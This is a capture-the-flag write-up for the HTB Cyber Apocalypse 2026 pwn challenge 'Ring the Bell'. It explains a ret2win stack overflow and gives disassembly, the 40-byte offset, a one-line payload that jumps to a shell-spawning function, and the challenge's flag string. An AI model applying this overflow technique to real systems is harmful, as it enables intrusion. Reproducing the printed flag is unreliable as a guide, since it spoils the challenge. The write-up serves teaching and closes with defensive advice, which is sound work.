---
title: "Ring the Bell — HTB Cyber Apocalypse 2026 (The Salt Crown)"
author: "Shakir Mahmood"
category: "Pwn"
difficulty: "Very Easy"
event: "HTB Cyber Apocalypse 2026 — The Salt Crown"
flag: "HTB{R1ng4_R1ng4_R1111111nG_20c6ef64ecac6120044549676b21ce3b}"
tags: [pwn, ret2win, stack-overflow, shell]
lang: en
---

# Ring the Bell

> *One bell pattern clears a street faster than any order: three short tolls, a pause, then two long ones. Get the pattern wrong, and every guard in earshot will know.*

**TL;DR** — This is a clean ret2win pwn challenge. The binary reads `0x60` bytes into a `0x20` stack buffer in `main`, so the saved return address is reachable at offset 40. A hidden `bell()` function at `0x40176d` calls `execl("/bin/sh", "sh", NULL)`. Send `b"A"*40 + p64(0x40176d)`, then use the shell to read `flag.txt`.

---

## 1. Recon / first contact

The challenge provided a single ELF binary named `ring_the_bell` and a spawned TCP service.

Disassembly showed named symbols, including:

```text
main 0x40179b
bell 0x40176d
```

The `bell()` function was the win function:

```text
0040176d: endbr64
00401771: push     rbp
00401772: mov      rbp, rsp
00401775: mov      edx, 0
0040177a: lea      rax, [rip + 0x8de]
00401781: mov      rsi, rax
00401784: lea      rax, [rip + 0x8d7]
0040178b: mov      rdi, rax
00401793: call     0x401190
```

The PLT call resolves to `execl`, with the string arguments for `/bin/sh` and `sh`.

## 2. The vulnerability, de-lored

The vulnerable part of `main` is straightforward:

```text
004017a3: sub      rsp, 0x20
...
004017f9: lea      rax, [rbp - 0x20]
004017fd: mov      edx, 0x60
00401802: mov      rsi, rax
00401805: mov      edi, 0
0040180a: call     0x401150
```

That is `read(0, rbp-0x20, 0x60)`: 96 bytes into a 32-byte local buffer. The saved return address sits after:

```text
0x20 bytes buffer + 0x8 saved rbp = 40 bytes
```

## 3. Approach & solution

No shellcode or long ROP chain was needed because the binary already contains a function that spawns a shell. The payload is:

```python
payload = b"A" * 40 + struct.pack("<Q", 0x40176D)
```

After the function returns into `bell()`, the process becomes `/bin/sh`, so the exploit sends:

```text
cat flag.txt; cat /flag.txt
```

The duplicate path is harmless and covers both common CTF layouts.

## 4. Getting the flag

Running the solver against the live service returned:

```text
FLAG: HTB{R1ng4_R1ng4_R1111111nG_20c6ef64ecac6120044549676b21ce3b}
```

## Why it matters / defensive takeaways

This is the classic consequence of an unchecked stack read: one oversized input can redirect control flow to existing code. Compile-time hardening helps, but the root fix is to bound reads to the actual destination size and remove unused privileged helper functions from production binaries. Defenders should also enable PIE, stack canaries, and control-flow protections so simple fixed-address ret2win payloads do not work.

---

> **By Shakir Mahmood** — HTB & Instagram: [@sudoshaker](https://app.hackthebox.com/users/sudoshaker) · GitHub: [drengir1](https://github.com/drengir1) · LinkedIn: [Shakir Mahmoud](https://www.linkedin.com/in/shaker-mahmoud-0726ba305/)

*Part of a full HTB Cyber Apocalypse 2026 "The Salt Crown" write-up series.*
